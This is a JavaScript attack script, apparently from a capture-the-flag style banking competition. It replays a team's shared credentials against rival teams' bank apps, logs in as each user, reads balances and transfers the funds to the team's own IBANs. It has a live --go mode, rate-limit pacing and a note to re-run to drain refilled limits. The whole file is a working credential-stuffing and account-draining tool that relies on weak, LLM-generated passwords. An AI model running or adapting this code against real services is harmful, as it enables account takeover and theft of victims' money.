// Half-2 weapon: replay the half-1 breach against a Red target.
// Original usernames are a shared/generic set across teams and passwords are
// LLM-generated (not truly random), so a target's original users often accept the
// credentials from OUR team sheet (or close variants). For each original user we
// log in to the target, read the balance, and move it to one of OUR team IBANs.
//
//   node creds-replay.js <targetUrl>                 # DRY-RUN: login + balance + plan, no money moved
//   node creds-replay.js <targetUrl> --go            # actually confirm the transfers
//   node creds-replay.js <targetUrl> --dest FR76...  # force a specific landing IBAN (default: first team IBAN)
//
// Rules respected: arena targets only (no kyber.vc / local / our own bank); money
// lands only on our team IBANs; we use EXISTING original logins (not sign-ups), so
// the 2-accounts-per-target cap does not apply. Passwords are never printed.
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { TargetBank, Pacer, assertArenaTarget } from './bankclient.js';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const SECRETS = path.join(HERE, '..', '..', 'secrets');
const OUR_HOSTS = /178[.-]32[.-]85[.-]125/; // never attack our own bank

// --- read our team sheet (originals + team IBANs) without ever printing secrets ---
function walk(node, fn, key) {
  fn(node, key);
  if (Array.isArray(node)) node.forEach((v, i) => walk(v, fn, String(i)));
  else if (node && typeof node === 'object') for (const [k, v] of Object.entries(node)) walk(v, fn, k);
}
const pick = (o, ks) => { for (const k of ks) if (typeof o[k] === 'string' && o[k]) return o[k]; return null; };
function loadSheet() {
  const sheet = JSON.parse(fs.readFileSync(path.join(SECRETS, 'team_sheet.json'), 'utf8'));
  const users = [], teamIbans = [];
  walk(sheet, (node, key) => {
    if (typeof node === 'string' && /iban/i.test(key || '') && /team|attack/i.test(key || '')) teamIbans.push(node);
    if (Array.isArray(node) && /iban/i.test(key || '')) node.forEach((x) => typeof x === 'string' && teamIbans.push(x));
    if (node && typeof node === 'object' && !Array.isArray(node)) {
      const token = Object.values(node).find((v) => typeof v === 'string' && v.startsWith('mbu-'));
      if (token) {
        const username = pick(node, ['username', 'user', 'login', 'user_name', 'name']);
        const password = pick(node, ['password', 'pass', 'pwd']);
        if (username && password) users.push({ username, password });
      }
    }
  });
  return { users, teamIbans: [...new Set(teamIbans.map((s) => s.replace(/\s/g, '')))] };
}

const num = (s) => { const m = String(s || '').replace(/[^0-9.,]/g, '').replace(/\.(?=\d{3}\b)/g, '').replace(',', '.'); const n = parseFloat(m); return Number.isFinite(n) ? n : null; };

async function loggedIn(bank) {
  // After login we land somewhere; a logged-in client can open /account with a balance.
  await bank.get('/account');
  if (bank.redirect && /login/i.test(bank.redirect)) return false;
  return /balance|solde|account|iban/i.test(bank.page);
}

// Best-effort generic 2-step transfer: prepare, then confirm (spec-shaped).
async function drain(bank, destIban, amountEuros, go) {
  await bank.get('/transfer');
  const names = bank.fieldNames('/transfer');
  const ibanField = names.find((n) => /iban/i.test(n) && !/hidden|ref|account_ref/i.test(n)) || 'to_iban';
  const amtField = names.find((n) => /amount|montant/i.test(n)) || 'amount';
  await bank.post('/transfer', bank.form({ [ibanField]: destIban, [amtField]: String(amountEuros) }));
  const prep = { status: bank.status, flash: bank.flash() };
  const challenged = /question|answer|challenge|how much is|combien/i.test(bank.page) && !/confirm/i.test(bank.page);
  if (!go) return { ...prep, step: 'prepared (dry-run, not confirmed)', challenged };
  // confirm step: re-post the confirm form's hidden fields (CSRF token etc.)
  await bank.post('/transfer/confirm', bank.hidden());
  return { status: bank.status, flash: bank.flash(), step: 'confirmed', challenged };
}

async function main() {
  const args = process.argv.slice(2);
  const target = args.find((a) => !a.startsWith('--'));
  const go = args.includes('--go');
  const destArg = (args[args.indexOf('--dest') + 1] && !args[args.indexOf('--dest') + 1].startsWith('--')) ? args[args.indexOf('--dest') + 1] : null;
  if (!target) { console.error('usage: node creds-replay.js <targetUrl> [--go] [--dest FR76...]'); process.exit(1); }
  assertArenaTarget(target);
  if (OUR_HOSTS.test(target)) { console.error('refused: that is our own bank'); process.exit(1); }

  const { users, teamIbans } = loadSheet();
  const dest = destArg || teamIbans[0];
  if (!dest) { console.error('no team IBAN found to land money on'); process.exit(1); }

  console.log(`\nTarget : ${assertArenaTarget(target)}`);
  console.log(`Landing IBAN : ${dest.slice(0, 4)}…${dest.slice(-4)}`);
  console.log(`Mode   : ${go ? 'LIVE (--go): transfers will be confirmed' : 'DRY-RUN: login + balance + plan only, no money moved'}`);
  console.log(`Trying ${users.length} original logins (passwords hidden)\n`);

  const pacer = new Pacer(3); // <=3 actions / minute / target
  let hits = 0, planned = 0;
  for (const u of users) {
    await pacer.wait();
    const bank = new TargetBank(target, { label: 'replay' });
    await bank.login(u.username, u.password);
    const ok = await loggedIn(bank);
    if (!ok) { console.log(`  ✗ ${u.username.padEnd(20)} login refused`); continue; }
    hits++;
    const acct = await bank.account();
    const bal = num(acct.balance);
    const amount = bal && bal > 0 ? Math.min(bal, 2000) : 1; // target caps to the 5-min limit
    let r;
    try { r = await drain(bank, dest, amount, go); } catch (e) { r = { step: 'error', flash: String(e.message || e) }; }
    planned += amount;
    console.log(`  ✓ ${u.username.padEnd(20)} balance=${acct.balance ?? '?'}  -> ${go ? 'SENT' : 'would send'} ${amount}  [${r.step}${r.challenged ? ', CHALLENGE present — needs manual solve' : ''}] ${r.flash || ''}`);
    await bank.logout().catch(() => {});
  }
  console.log(`\n${hits}/${users.length} logins worked. ${go ? 'Sent' : 'Would move'} ~${planned} EUR (target caps each to its 5-min limit). Re-run to drain refilled limits.`);
}
main().catch((e) => { console.error('fatal:', e.message); process.exit(1); });
